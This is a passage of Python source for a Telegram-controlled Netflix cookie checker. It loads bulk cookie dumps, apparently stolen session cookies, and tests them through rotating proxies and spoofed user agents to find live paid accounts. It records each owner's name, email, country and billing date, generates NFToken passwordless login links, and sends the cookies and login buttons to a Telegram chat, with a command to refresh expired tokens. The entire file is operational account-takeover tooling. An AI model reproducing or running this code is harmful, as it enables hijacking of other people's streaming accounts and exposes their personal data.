        ("nextBillingDate", r'"(?:formattedNextBillingDate|nextBillingDate)"\s*:\s*"([^"]+)"'),
    ):
        if not extracted.get(k):
            match = re.search(pat, response_text)
            if match:
                extracted[k] = decode_netflix_value(match.group(1))
    plan_lower = (extracted.get("localizedPlanName") or "").lower()
    if not extracted.get("videoQuality") and plan_lower:
        if "premium" in plan_lower:
            extracted["videoQuality"] = "4K UHD"
        elif "standard" in plan_lower:
            extracted["videoQuality"] = "1080p FHD"
        elif "basic" in plan_lower:
            extracted["videoQuality"] = "720p HD"
        elif "mobile" in plan_lower:
            extracted["videoQuality"] = "480p"
    extracted.setdefault("holdStatus", None)
    return extracted

def normalize_plan_key(plan_name):
    if not plan_name:
        return "unknown"
    simplified = "".join(ch for ch in unicodedata.normalize("NFKD", plan_name) if not unicodedata.combining(ch))
    return re.sub(r"[^\w]+", "_", simplified.lower(), flags=re.UNICODE).strip("_") or "unknown"

def derive_plan_info(info, is_subscribed):
    raw_plan = decode_netflix_value(info.get("localizedPlanName"))
    if not is_subscribed and not raw_plan:
        return "free", "Free"
    norm = normalize_plan_key(raw_plan) if raw_plan else ""
    aliases = {
        "premium": {"premium", "premium_extra_member", "extra_member_premium"},
        "standard_with_ads": {"standard_with_ads", "standardwithads", "estandar_con_anuncios", "padrao_com_anuncios"},
        "standard": {"standard", "estandar", "padrao"},
        "basic": {"basic", "basic_with_ads", "basico"},
        "mobile": {"mobile", "ponsel", "movil"},
    }
    for canonical, vals in aliases.items():
        if norm in vals:
            return canonical, get_canonical_output_label(canonical)
    return (norm, raw_plan) if raw_plan else ("unknown", "Unknown")

def is_extra_member_account(info):
    combined = f"{info.get('localizedPlanName') or ''} {info.get('membershipStatus') or ''}".lower()
    return any(tok in combined for tok in ("extra member", "extra_member", "miembro extra", "assinante extra"))

def is_subscribed_account(info):
    status = normalize_plan_key((info or {}).get("membershipStatus"))
    return status == "current_member" or is_extra_member_account(info)

def is_on_hold_account(info):
    hold_value = format_boolean_label((info or {}).get("holdStatus"))
    if hold_value is not None:
        return hold_value == "Yes"
    ms = normalize_plan_key((info or {}).get("membershipStatus"))
    return any(tok in ms for tok in ("hold", "past_due", "payment_retry", "paused", "suspend"))

def derive_output_plan_bucket(info, is_subscribed):
    plan_key, plan_name = derive_plan_info(info, is_subscribed)
    folder_label = get_canonical_output_label(plan_key)
    return plan_key, folder_label, plan_name or folder_label

# ----------------------------------------------------------------------
# NFToken creation + automatic expiry refresh cache
# ----------------------------------------------------------------------
_nftoken_cache = {}
_nftoken_cache_lock = threading.Lock()

def get_nftoken_expiry_utc(expires=None):
    normalized = decode_netflix_value(expires)
    if isinstance(normalized, str) and normalized.strip().isdigit():
        ts = int(normalized.strip())
        if len(str(abs(ts))) == 13:
            ts //= 1000
        return datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    return (datetime.now(timezone.utc) + timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S UTC")

def get_nftoken_expiry_unix(expires_at_utc):
    cleaned = decode_netflix_value(expires_at_utc)
    if not cleaned:
        return None
    try:
        return int(datetime.strptime(cleaned, "%Y-%m-%d %H:%M:%S UTC").replace(tzinfo=timezone.utc).timestamp())
    except Exception:
        return None

def has_usable_nftoken(nftoken_data):
    if not isinstance(nftoken_data, dict):
        return False
    token = decode_netflix_value(nftoken_data.get("token"))
    return bool(token and token.lower() not in {"unavailable", "unknown", "none", "null", "false"})

def is_nftoken_expiring_or_expired(nftoken_data, margin_seconds=NFTOKEN_REFRESH_MARGIN_SECONDS):
    if not has_usable_nftoken(nftoken_data):
        return True
    exp_unix = get_nftoken_expiry_unix(nftoken_data.get("expires_at_utc"))
    return True if exp_unix is None else time.time() >= (exp_unix - margin_seconds)

def create_nftoken(cookie_dict, attempts=1, force_refresh=False):
    netflix_id = decode_netflix_value(cookie_dict.get("NetflixId"))
    if not netflix_id:
        return None, "Missing required cookies for NFToken"
    if not force_refresh:
        with _nftoken_cache_lock:
            cached = _nftoken_cache.get(netflix_id)
            if cached and not is_nftoken_expiring_or_expired(cached):
                return dict(cached), None
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"
    for _ in range(max(1, int(attempts or 1))):
        try:
            r = requests.get(NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS, headers=headers, timeout=30, verify=False)
            if r.status_code != 200:
                continue
            token_data = ((((r.json().get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
            token = decode_netflix_value(token_data.get("token"))
            if token:
                payload = {"token": token, "expires_at_utc": get_nftoken_expiry_utc(token_data.get("expires"))}
                with _nftoken_cache_lock:
                    _nftoken_cache[netflix_id] = dict(payload)
                return payload, None
        except Exception:
            continue
    return None, "NFToken API error"

def refresh_nftoken_if_expired(cookie_dict, nftoken_data=None, attempts=2):
    if nftoken_data and not is_nftoken_expiring_or_expired(nftoken_data):
        return nftoken_data, False
    refreshed, _ = create_nftoken(cookie_dict, attempts=max(2, attempts), force_refresh=True)
    return (refreshed, True) if has_usable_nftoken(refreshed) else (nftoken_data, False)

def get_nftoken_mode(config):
    raw = config.get("nftoken", False)
    if isinstance(raw, bool):
        return "both" if raw else "false"
    mode = str(raw).strip().lower()
    if mode in {"false", "off", "none", "disabled", "0"}:
        return "false"
    if mode in {"pc", "desktop"}:
        return "pc"
    if mode in {"mobile", "phone"}:
        return "mobile"
    return "both"

def get_add_emojis_mode(config):
    raw = (config or {}).get("add_emojis", "webhook")
    if isinstance(raw, bool):
        return "both" if raw else "false"
    mode = str(raw).strip().lower()
    if mode in {"false", "off", "none", "disabled", "0"}:
        return "false"
    if mode in {"txt", "file"}:
        return "txt"
    if mode in {"both", "all", "true"}:
        return "both"
    return "webhook"

def build_nftoken_links(token, mode):
    tok = decode_netflix_value(token)
    if not tok or (mode or "false").lower() == "false":
        return []
    if mode == "pc":
        return [("PC Login", f"https://www.netflix.com/?nftoken={tok}")]
    if mode == "mobile":
        return [("Phone Login", f"https://www.netflix.com/unsupported?nftoken={tok}")]
    return [
        ("Phone Login", f"https://www.netflix.com/unsupported?nftoken={tok}"),
        ("PC Login", f"https://www.netflix.com/login?nftoken={tok}"),
        ("TV Login", f"https://www.netflix.com/tv2?nftoken={tok}"),
    ]

def normalize_output_value(value, unknown_fallback="UNKNOWN"):
    cleaned = decode_netflix_value(value)
    if cleaned is None or cleaned == "" or str(cleaned).strip().lower() in {"false", "none", "null"}:
        return unknown_fallback
    return cleaned

def country_code_to_flag(country_code):
    raw = (decode_netflix_value(country_code) or "").strip().upper()
    return "".join(chr(127397 + ord(ch)) for ch in raw) if (len(raw) == 2 and raw.isalpha()) else ""

def format_country_with_flag(country_value, unknown_fallback="UNKNOWN"):
    norm = normalize_output_value(country_value, unknown_fallback=unknown_fallback)
    flag = country_code_to_flag(norm)
    return f"{norm} {flag}" if flag else norm

def parse_localized_date(cleaned):
    if not cleaned:
        return None
    for fmt in ("%Y-%m-%d", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%dT%H:%M:%S.%f"):
        try:
            return datetime.strptime(cleaned, fmt)
        except Exception:
            continue
    return None

def format_display_date(value):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return "UNKNOWN"
    parsed = parse_localized_date(cleaned)
    return parsed.strftime("%B %d, %Y").replace(" 0", " ") if parsed else cleaned

# ----------------------------------------------------------------------
# Hit File Formatting (NO Telegram: https://t.me/boulizcloudd line)
# ----------------------------------------------------------------------
def format_cookie_file(info, cookie_content, config, is_subscribed, nftoken_data=None):
    nftoken_mode = get_nftoken_mode(config)
    divider = "-" * 98
    _, plan_label = derive_plan_info(info, is_subscribed)
    lines = [
        f"Name: {normalize_output_value(info.get('accountOwnerName'))}",
        f"Email: {normalize_output_value(info.get('email'))}",
        f"Country: {normalize_output_value(info.get('countryOfSignup'))}",
        f"Plan: {plan_label}",
        f"Quality: {normalize_output_value(info.get('videoQuality'))}",
        f"Next Billing: {format_display_date(info.get('nextBillingDate'))}",
    ]
    if is_subscribed and nftoken_mode != "false" and has_usable_nftoken(nftoken_data):
        lines.extend(["", divider, "", f"NFToken: {nftoken_data['token']}"])
        for label, link in build_nftoken_links(nftoken_data["token"], nftoken_mode):
            lines.append(f"{label}: {link}")
        if nftoken_data.get("expires_at_utc"):
            lines.append(f"Valid Till (UTC): {nftoken_data['expires_at_utc']}")
    lines.extend(["", divider, "", cookie_content.strip(), ""])
    return "\n".join(lines)

def strip_legacy_telegram_line(text):
    cleaned = re.sub(r"(?im)^telegram:\s*https?://t\.me/boulizcloudd\s*\r?\n?", "", text or "")
    return cleaned.lstrip("\r\n")

def parse_hit_file_details(content):
    cleaned = strip_legacy_telegram_line(content)
    fields = {}
    for key in ("Name", "Email", "Country", "Plan", "Quality", "Next Billing", "NFToken", "Phone Login", "TV Login", "PC Login"):
        m = re.search(rf"(?im)^{re.escape(key)}\s*:\s*(.+)$", cleaned)
        if m:
            fields[key] = m.group(1).strip()
    token = fields.get("NFToken", "")
    phone = fields.get("Phone Login") or (f"https://www.netflix.com/unsupported?nftoken={token}" if token else "")
    tv = fields.get("TV Login") or (f"https://www.netflix.com/tv2?nftoken={token}" if token else "")
    pc = fields.get("PC Login") or (f"https://www.netflix.com/login?nftoken={token}" if token else "")
    return {
        "phone_login": phone,
        "tv_login": tv,
        "pc_login": pc,
        "name": fields.get("Name") or "UNKNOWN",
        "email": fields.get("Email") or "UNKNOWN",
        "country": fields.get("Country") or "UNKNOWN",
        "plan": fields.get("Plan") or "UNKNOWN",
        "quality": fields.get("Quality") or "UNKNOWN",
        "next_billing": fields.get("Next Billing") or "UNKNOWN",
    }

def build_selected_account_card(details):
    return (
        f"```\nPhone Login: {details['phone_login']}\n```\n"
        f"```TV Login:  {details['tv_login']}\n```\n"
        f"```\nPC Login: {details['pc_login']}\n```\n"
        f"Name: {details['name']}\n"
        f"Email: {details['email']}\n"
        f"Country: {details['country']}\n"
        f"Plan: {details['plan']}\n"
        f"Quality: {details['quality']}\n"
        f"Next Billing: {details['next_billing']}"
    )

def build_telegram_inline_keyboard(nftoken_data, nftoken_mode):
    if not has_usable_nftoken(nftoken_data):
        return None
    token = nftoken_data["token"]
    if nftoken_mode == "pc":
        buttons = [[{"text": "PC Login", "url": f"https://www.netflix.com/login?nftoken={token}"}]]
    elif nftoken_mode == "mobile":
        buttons = [[{"text": "Phone Login", "url": f"https://www.netflix.com/unsupported?nftoken={token}"}]]
    else:
        buttons = [
            [
                {"text": "Phone Login", "url": f"https://www.netflix.com/unsupported?nftoken={token}"},
                {"text": "PC Login", "url": f"https://www.netflix.com/login?nftoken={token}"},
            ],
            [{"text": "TV Login", "url": f"https://www.netflix.com/tv2?nftoken={token}"}],
        ]
    return {"inline_keyboard": buttons}

def build_telegram_full_message(config, info, is_subscribed, output_filename, nftoken_data=None, use_emojis=True):
    _, plan_label = derive_plan_info(info, is_subscribed)
    country_display = format_country_with_flag(info.get("countryOfSignup"))
    lines = [
        f"<b>{html.escape(plan_label.upper())} HIT</b>",
        f"<b>Email:</b> <code>{html.escape(normalize_output_value(info.get('email')))}</code>",
        f"<b>Country:</b> {html.escape(country_display)}",
        f"<b>Plan:</b> <code>{html.escape(plan_label)}</code>",
        f"<b>Expiry:</b> {html.escape(format_display_date(info.get('nextBillingDate')))}",
        f"<b>File:</b> <code>{html.escape(output_filename)}</code>",
    ]
    keyboard = build_telegram_inline_keyboard(nftoken_data, get_nftoken_mode(config)) if has_usable_nftoken(nftoken_data) else None
    return "\n".join(lines), keyboard

def _post_telegram(bot_token, method, payload=None, files=None, data=None, timeout=20):
    if not bot_token:
        return None
    url = f"https://api.telegram.org/bot{bot_token}/{method}"
    try:
        if files is not None:
            r = requests.post(url, data=data or {}, files=files, timeout=timeout)
        else:
            r = requests.post(url, json=payload or {}, timeout=timeout)
        res = r.json() if r.ok else None
        if isinstance(res, dict) and not res.get("ok") and "effect" in str(res.get("description", "")).lower():
            if payload and "message_effect_id" in payload:
                clean = dict(payload)
                clean.pop("message_effect_id", None)
                return requests.post(url, json=clean, timeout=timeout).json()
            if data and "message_effect_id" in data:
                clean_data = dict(data)
                clean_data.pop("message_effect_id", None)
                return requests.post(url, data=clean_data, files=files, timeout=timeout).json()
        return res
    except Exception:
        return None

def send_telegram(bot_token, chat_id, message_text, file_name=None, file_content=None, reply_markup=None, message_effect_id=None, parse_mode="HTML"):
    if not bot_token or not chat_id:
        return None
    effect = (message_effect_id or "").strip()
    if file_name and file_content is not None:
        data = {"chat_id": str(chat_id), "caption": message_text}
        if parse_mode:
            data["parse_mode"] = parse_mode
        if reply_markup:
            data["reply_markup"] = json.dumps(reply_markup)
        if effect:
            data["message_effect_id"] = effect
        return _post_telegram(
            bot_token,
            "sendDocument",
            files={"document": (file_name, file_content.encode("utf-8"), "text/plain")},
            data=data,
        )
    payload = {
        "chat_id": str(chat_id),
        "text": message_text,
        "disable_web_page_preview": True,
    }
    if parse_mode:
        payload["parse_mode"] = parse_mode
    if reply_markup:
        payload["reply_markup"] = json.dumps(reply_markup)
    if effect:
        payload["message_effect_id"] = effect
    return _post_telegram(bot_token, "sendMessage", payload=payload)

def edit_telegram_message(bot_token, chat_id, message_id, text, reply_markup=None):
    if not bot_token or not chat_id or not message_id:
        return None
    payload = {
        "chat_id": str(chat_id),
        "message_id": int(message_id),
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if reply_markup:
        payload["reply_markup"] = json.dumps(reply_markup)
    return _post_telegram(bot_token, "editMessageText", payload=payload, timeout=15)

def send_notifications(config, info, is_subscribed, output_filename, formatted_cookie, raw_cookie_content, nftoken_data=None, message_effect_id=None):
    if not is_subscribed or is_on_hold_account(info):
        return
    tg = (config.get("notifications") or {}).get("telegram") or {}
    if not tg.get("enabled"):
        return
    plan_key, _ = derive_plan_info(info, is_subscribed)
    if not is_plan_allowed_for_notifications(tg, plan_key):
        return
    msg, keyboard = build_telegram_full_message(config, info, is_subscribed, output_filename, nftoken_data)
    mode = str(tg.get("mode", "full")).lower()
    if mode == "cookie":
        send_telegram(tg.get("bot_token", ""), tg.get("chat_id", ""), msg, output_filename, raw_cookie_content, message_effect_id=message_effect_id)
    elif mode == "nftoken":
        send_telegram(tg.get("bot_token", ""), tg.get("chat_id", ""), msg, reply_markup=keyboard, message_effect_id=message_effect_id)
    else:
        send_telegram(tg.get("bot_token", ""), tg.get("chat_id", ""), msg, output_filename, formatted_cookie, reply_markup=keyboard, message_effect_id=message_effect_id)

# ----------------------------------------------------------------------
# ZIP extraction & Cookie-Source Pooled Session
# ----------------------------------------------------------------------
def extract_zip_into_vps(zip_path, dest_root=None):
    target_root = dest_root or os.path.join(EXTRACTED_ROOT, datetime.now().strftime("%Y%m%d_%H%M%S"))
    os.makedirs(target_root, exist_ok=True)
    extracted_files = []
    real_root = os.path.realpath(target_root)
    with zipfile.ZipFile(zip_path, "r") as zf:
        for member in zf.infolist():
            if member.is_dir():
                continue
            member_name = member.filename.replace("\\", "/")
            if member_name.startswith("/") or ".." in member_name.split("/"):
                continue
            out_path = os.path.realpath(os.path.join(real_root, member_name))
            if not out_path.startswith(real_root + os.sep):
                continue
            os.makedirs(os.path.dirname(out_path), exist_ok=True)
            with zf.open(member, "r") as src, open(out_path, "wb") as dst:
                shutil.copyfileobj(src, dst)
            if out_path.lower().endswith((".txt", ".json")):
                extracted_files.append(out_path)
    return target_root, extracted_files

def get_cookie_tasks_from_source(source_path, country_filter="ALL"):
    tasks = []
    country_norm = (country_filter or "ALL").strip().upper()

    def _add_file(path, fname):
        try:
            with open(path, "r", encoding="utf-8", errors="ignore") as f:
                content = f.read()
        except Exception:
            return
        bundles = extract_netflix_cookie_bundles(content)
        if not bundles:
            return
        total = len(bundles)
        for b in bundles:
            tasks.append({
                "kind": "bundle",
                "cookie_file": fname,
                "cookie_path": path,
                "bundle": b,
                "bundle_index": b.get("index", 1),
                "bundle_total": total,
                "country_filter": country_norm,
            })

    if os.path.isfile(source_path):
        if source_path.lower().endswith(".zip"):
            _, extracted = extract_zip_into_vps(source_path)
            for p in extracted:
                _add_file(p, os.path.basename(p))
        else:
            _add_file(source_path, os.path.basename(source_path))
    elif os.path.isdir(source_path):
        for root, _, files in os.walk(source_path):
            for fname in sorted(files):
                p = os.path.join(root, fname)
                if fname.lower().endswith(".zip"):
                    _, extracted = extract_zip_into_vps(p)
                    for ep in extracted:
                        _add_file(ep, os.path.basename(ep))
                elif fname.lower().endswith((".txt", ".json")):
                    _add_file(p, fname)
    return tasks

def _build_pooled_session(cookies):
    client = requests.Session()
    client.trust_env = False
    adapter = HTTPAdapter(pool_connections=64, pool_maxsize=64, max_retries=Retry(total=2, backoff_factor=0.3))
    client.mount("http://", adapter)
    client.mount("https://", adapter)
    client.headers.update({
        "User-Agent": random.choice(SOURCE_USER_AGENTS),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
    })
    for k, v in cookies.items():
        client.cookies.set(k, urllib.parse.unquote(str(v)), domain=".netflix.com", path="/")
    return client

def get_account_page(session, proxy=None, request_timeout=15, fallback_account_page=False):
    merged_info = {}
    last_text, last_status = "", 0
    for url in SOURCE_ENDPOINTS:
        try:
            r = session.get(url, proxies=proxy, timeout=request_timeout, allow_redirects=True)
            last_status = r.status_code
            if r.status_code == 200 and r.text and "/login" not in r.url.lower():
                last_text = r.text
                merged_info = merge_info(extract_info(r.text), merged_info)
                if has_complete_account_info(merged_info) and not fallback_account_page:
                    break
        except Exception:
            continue
    return last_text, last_status, merged_info or None

# ----------------------------------------------------------------------
# Hit File Loader
# ----------------------------------------------------------------------
def _candidate_hit_roots():
    roots = [os.path.join(RESULTS_ROOT, "hits")]
    if os.path.isdir(RESULTS_ROOT):
        for entry in sorted(os.listdir(RESULTS_ROOT)):
            full = os.path.join(RESULTS_ROOT, entry)
            if os.path.isdir(full) and entry != "hits":
                roots.append(full)
    return roots

def list_hit_files(plan_filter=None, country_filter="ALL"):
    files_out = []
    seen = set()
    country_norm = (country_filter or "ALL").strip().upper()
    plan_norm = (plan_filter or "").strip().lower()

    for root in _candidate_hit_roots():
        if not os.path.isdir(root):
            continue
        for current_root, _, files in os.walk(root):
            for fname in sorted(files):
                if not fname.lower().endswith(".txt"):
                    continue
                fpath = os.path.join(current_root, fname)
                real = os.path.realpath(fpath)
                if real in seen:
                    continue
                seen.add(real)
                rel = os.path.relpath(fpath, RESULTS_ROOT).replace("\\", "/")
                parts = rel.split("/")
                plan_name = parts[1] if len(parts) >= 3 and parts[0] == "hits" else (parts[0] if len(parts) >= 2 else "Hits")
                if plan_norm and plan_norm != "all" and plan_name.lower() != plan_norm:
                    continue
                if country_norm != "ALL" and not fname.upper().startswith(country_norm + "_"):
                    continue
                files_out.append({
                    "path": fpath,
                    "name": fname,
                    "rel": rel,
                    "plan": plan_name,
                    "size": os.path.getsize(fpath),
                })
    return files_out

# ----------------------------------------------------------------------
# Core Checker
# ----------------------------------------------------------------------
def check_cookies(cookie_source, num_threads=None, config=None, country_filter="ALL", progress_cb=None, message_effect_id=None, speed_mode="smooth"):
    if config is None:
        config, _ = load_config()
    if num_threads is None:
        num_threads = DEFAULT_THREADS
    num_threads = max(1, min(MAX_THREADS, int(num_threads)))

    create_base_folders()
    counts = {"hits": 0, "skipped_free": 0, "skipped_on_hold": 0, "dead": 0, "errors": 0, "processed": 0}
    plan_counts = {p: 0 for p in HIT_PLAN_FOLDERS}
    proxies = load_proxies()
    retries_cfg = config.get("retries", {})
    perf_cfg = config.get("performance", {})
    max_retry_attempts = max(1, int(retries_cfg.get("error_proxy_attempts", 3)))
    nftoken_retry_attempts = max(1, int(retries_cfg.get("nftoken_attempts", 1)))
    request_timeout = max(5, int(perf_cfg.get("request_timeout_seconds", 15)))
    fallback_account_page = bool(perf_cfg.get("fallback_account_page", False))
    retryable_status = {403, 429, 500, 502, 503, 504}
    country_norm = (country_filter or "ALL").strip().upper()

    tasks = [t for t in get_cookie_tasks_from_source(cookie_source, country_norm) if t.get("kind") == "bundle"]
    total_tasks = len(tasks)
    if not tasks:
        return {"total": 0, "counts": counts, "plans": plan_counts}

    task_queue = queue.Queue()
    for t in tasks:
        task_queue.put(t)

    stats_lock = threading.Lock()
    hits_root = os.path.join(RESULTS_ROOT, "hits")
    for p in HIT_PLAN_FOLDERS:
        os.makedirs(os.path.join(hits_root, p), exist_ok=True)

    def get_next_proxy(used):
        if not proxies:
            return None, None
        avail = [i for i in range(len(proxies)) if i not in used] or list(range(len(proxies)))
        idx = random.choice(avail)
        return proxies[idx], idx

    def process_task(task):
        bundle = task["bundle"]
        netscape_content = bundle.get("netscape_text", "")
        cookies = bundle.get("cookies") or cookies_dict_from_netscape(netscape_content)
        if not cookies or not has_required_netflix_cookies(cookies):
            with stats_lock:
                counts["dead"] += 1
                counts["processed"] += 1
            return

        session = _build_pooled_session(cookies)
        used_proxies = set()
        status_code, response_text, extracted_info = 0, "", None
        for attempt in range(max_retry_attempts):
            proxy, p_idx = get_next_proxy(used_proxies)
            if p_idx is not None:
                used_proxies.add(p_idx)
            try:
                response_text, status_code, extracted_info = get_account_page(
                    session, proxy, request_timeout=request_timeout, fallback_account_page=fallback_account_page
                )
                if status_code == 200 and response_text:
                    break
                if status_code not in retryable_status:
                    break
            except Exception:
                if attempt == max_retry_attempts - 1:
                    with stats_lock:
                        counts["errors"] += 1
                        counts["processed"] += 1
                    return

        if status_code != 200 or not response_text:
            with stats_lock:
                counts["dead"] += 1
                counts["processed"] += 1
            return

        info = extracted_info or extract_info(response_text)
        country = (decode_netflix_value(info.get("countryOfSignup")) or "UNKNOWN").upper()
        if country_norm != "ALL" and country != country_norm:
            with stats_lock:
                counts["processed"] += 1
            return

        if not is_subscribed_account(info):
            with stats_lock:
                counts["skipped_free"] += 1
                counts["processed"] += 1
            return
        if is_on_hold_account(info):
            with stats_lock:
                counts["skipped_on_hold"] += 1
                counts["processed"] += 1
            return

        _, plan_folder, _ = derive_output_plan_bucket(info, True)
        if plan_folder not in HIT_PLAN_FOLDERS:
            plan_folder = "Standard"

        nftoken_data = None
        if get_nftoken_mode(config) != "false":
            nftoken_data, _ = create_nftoken(cookies, attempts=max(2, nftoken_retry_attempts))
            nftoken_data, _ = refresh_nftoken_if_expired(cookies, nftoken_data, attempts=2)

        safe_country = re.sub(r'[<>:"/\\|?*]+', "_", country).strip() or "UNKNOWN"
        safe_email = re.sub(r'[<>:"/\\|?*]+', "_", decode_netflix_value(info.get("email")) or f"user_{random.randint(1000,9999)}")
        filename = f"{safe_country}_{safe_email}.txt"
        out_path = os.path.join(hits_root, plan_folder, filename)
        formatted = format_cookie_file(info, netscape_content, config, True, nftoken_data)
        write_text_file_safely(out_path, formatted)

        with stats_lock:
            counts["hits"] += 1
            counts["processed"] += 1
            plan_counts[plan_folder] = plan_counts.get(plan_folder, 0) + 1

        send_notifications(config, info, True, filename, formatted, netscape_content, nftoken_data, message_effect_id=message_effect_id)

    def worker():
        while True:
            try:
                t = task_queue.get_nowait()
            except queue.Empty:
                break
            process_task(t)

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(num_threads)]
    for t in threads:
        t.start()

    frame_idx = 0
    join_timeout = 0.2 if speed_mode == "instant" else 0.6
    while any(t.is_alive() for t in threads):
        for t in threads:
            t.join(timeout=join_timeout)
        frame_idx = (frame_idx + 1) % len(SPINNER_FRAMES)
        if progress_cb:
            with stats_lock:
                snap_counts = dict(counts)
                snap_plans = dict(plan_counts)
            progress_cb(SPINNER_FRAMES[frame_idx], snap_counts, snap_plans, total_tasks)

    return {"total": total_tasks, "counts": counts, "plans": plan_counts}

# ----------------------------------------------------------------------
# Telegram UI Handler + Automatic Bot Commands Setup
# ----------------------------------------------------------------------
BOT_COMMANDS = [
    {"command": "start", "description": "Open checker UI & menu"},
    {"command": "hits", "description": "Browse & load saved hit files"},
    {"command": "effects", "description": "Set button message effect"},
    {"command": "speed", "description": "Toggle Smooth / Instant UI mode"},
    {"command": "check", "description": "Check VPS hits folder (or .zip)"},
    {"command": "country", "description": "Set country filter (ALL, IN, US)"},
    {"command": "threads", "description": "Set thread count (default 40)"},
    {"command": "refresh", "description": "Refresh expired NFToken links"},
    {"command": "status", "description": "Show VPS folders & hit counts"},
]

def setup_bot_commands(bot_token):
    if not bot_token:
        return
    _post_telegram(bot_token, "setMyCommands", payload={"commands": BOT_COMMANDS}, timeout=15)

def _main_menu_keyboard(state):
    eff_key = state.get("effect_key", "fire")
    eff_label = MESSAGE_EFFECT_PRESETS.get(eff_key, ("🔥 Fire", ""))[0]
    speed_label = "⚡ Instant" if state.get("speed", "smooth") == "instant" else "🐢 Smooth"
    return {
        "inline_keyboard": [
            [
                {"text": "▶ Run Check", "callback_data": "run_check"},
                {"text": "📂 Load Hits", "callback_data": "hits_menu:ALL:0"},
            ],
            [
                {"text": f"✨ Effect: {eff_label}", "callback_data": "effects_menu"},
                {"text": f"Mode: {speed_label}", "callback_data": "speed_toggle"},
            ],
            [
                {"text": f"🌍 {state.get('country', 'ALL')}", "callback_data": "country_cycle"},
                {"text": f"⚡ {state.get('threads', DEFAULT_THREADS)}T", "callback_data": "threads_cycle"},
                {"text": "📊 Status", "callback_data": "vps_status"},
            ],
            [
                {"text": "🔄 Refresh Tokens", "callback_data": "refresh_tokens"},
            ],
        ]
    }

def _effects_keyboard(active_key):
    rows = []
    row = []
    for key, (label, _) in MESSAGE_EFFECT_PRESETS.items():
        mark = "✓ " if key == active_key else ""
        row.append({"text": f"{mark}{label}", "callback_data": f"set_effect:{key}"})
        if len(row) == 2:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append([{"text": "⬅ Back", "callback_data": "back_main"}])
    return {"inline_keyboard": rows}

def _hits_browser_keyboard(files, plan_filter, page, page_size=6):
    total = len(files)
    max_page = max(0, (total - 1) // page_size)
    page = max(0, min(page, max_page))
    chunk = files[page * page_size:(page + 1) * page_size]

    rows = []
    plan_buttons = [{"text": "ALL", "callback_data": "hits_menu:ALL:0"}]
    for p in HIT_PLAN_FOLDERS:
        short = "Ads" if p == "Standard with ads" else p
        plan_buttons.append({"text": short, "callback_data": f"hits_menu:{quote(p)}:0"})
    rows.append(plan_buttons[:3])
    rows.append(plan_buttons[3:])

    for idx, item in enumerate(chunk):
        abs_idx = page * page_size + idx
        label = f"📄 [{item['plan'][:3]}] {item['name'][:28]}"
        rows.append([{"text": label, "callback_data": f"load_hit:{quote(plan_filter or 'ALL')}:{page}:{abs_idx}"}])

    nav = []
    if page > 0:
        nav.append({"text": "◀ Prev", "callback_data": f"hits_menu:{quote(plan_filter or 'ALL')}:{page - 1}"})
    if page < max_page:
        nav.append({"text": "Next ▶", "callback_data": f"hits_menu:{quote(plan_filter or 'ALL')}:{page + 1}"})
    if nav:
        rows.append(nav)
    rows.append([{"text": "⬅ Back", "callback_data": "back_main"}])
    return {"inline_keyboard": rows}

def _is_authorized(chat_id):
    allowed_raw = os.environ.get("TELEGRAM_ALLOWED_USERS", "").strip()
    if not allowed_raw:
        return True
    allowed = {x.strip() for x in allowed_raw.split(",") if x.strip()}
    return str(chat_id) in allowed

def _count_hits_tree():
    summary = {}
    for p in HIT_PLAN_FOLDERS:
        d = os.path.join(RESULTS_ROOT, "hits", p)
        summary[p] = len([f for f in os.listdir(d) if os.path.isfile(os.path.join(d, f))]) if os.path.isdir(d) else 0
    return summary

def _refresh_stored_hit_tokens(config):
    refreshed_count = 0
    hits_root = os.path.join(RESULTS_ROOT, "hits")
    for p in HIT_PLAN_FOLDERS:
        folder = os.path.join(hits_root, p)
        if not os.path.isdir(folder):
            continue
        for fname in os.listdir(folder):
            fpath = os.path.join(folder, fname)
            if not os.path.isfile(fpath):
                continue
            with open(fpath, "r", encoding="utf-8", errors="ignore") as f:
                text = strip_legacy_telegram_line(f.read())
            exp_match = re.search(r"Valid Till \(UTC\):\s*(.+)", text)
            current_meta = {"token": "cached", "expires_at_utc": exp_match.group(1).strip()} if exp_match else None
            if not is_nftoken_expiring_or_expired(current_meta):
                continue
            bundles = extract_netflix_cookie_bundles(text)
            if not bundles:
                continue
            new_tok, _ = create_nftoken(bundles[0].get("cookies") or {}, attempts=2, force_refresh=True)
            if has_usable_nftoken(new_tok):
                text = re.sub(r"NFToken:\s*\S+", f"NFToken: {new_tok['token']}", text)
                text = re.sub(r"Valid Till \(UTC\):\s*.+", f"Valid Till (UTC): {new_tok['expires_at_utc']}", text)
                write_text_file_safely(fpath, text)
                refreshed_count += 1
    return refreshed_count

def _download_telegram_file(bot_token, file_id, dest_path):
    meta = requests.get(f"https://api.telegram.org/bot{bot_token}/getFile", params={"file_id": file_id}, timeout=20).json()
    file_path = (meta.get("result") or {}).get("file_path")
    if not file_path:
        return False
    content = requests.get(f"https://api.telegram.org/file/bot{bot_token}/{file_path}", timeout=60).content
    os.makedirs(os.path.dirname(dest_path), exist_ok=True)
    with open(dest_path, "wb") as f:
        f.write(content)
    return True

def _format_check_animation(frame, counts, plans, total, country, threads, speed_mode, done=False):
    processed = counts.get("processed", 0)
    pct = int((processed / total) * 100) if total else 100
    filled = max(0, min(12, int((pct / 100) * 12)))
    bar = "█" * filled + "░" * (12 - filled)
    header = "✅ <b>Check Complete</b>" if done else f"{frame} <b>Checking Cookies...</b>"
    plan_line = " | ".join(f"{p[:3]}:{plans.get(p, 0)}" for p in HIT_PLAN_FOLDERS)
    return (
        f"{header}\n"
        f"<code>[{bar}] {pct}% ({processed}/{total})</code>\n"
        f"<b>Hits:</b> <code>{counts.get('hits', 0)}</code> | "
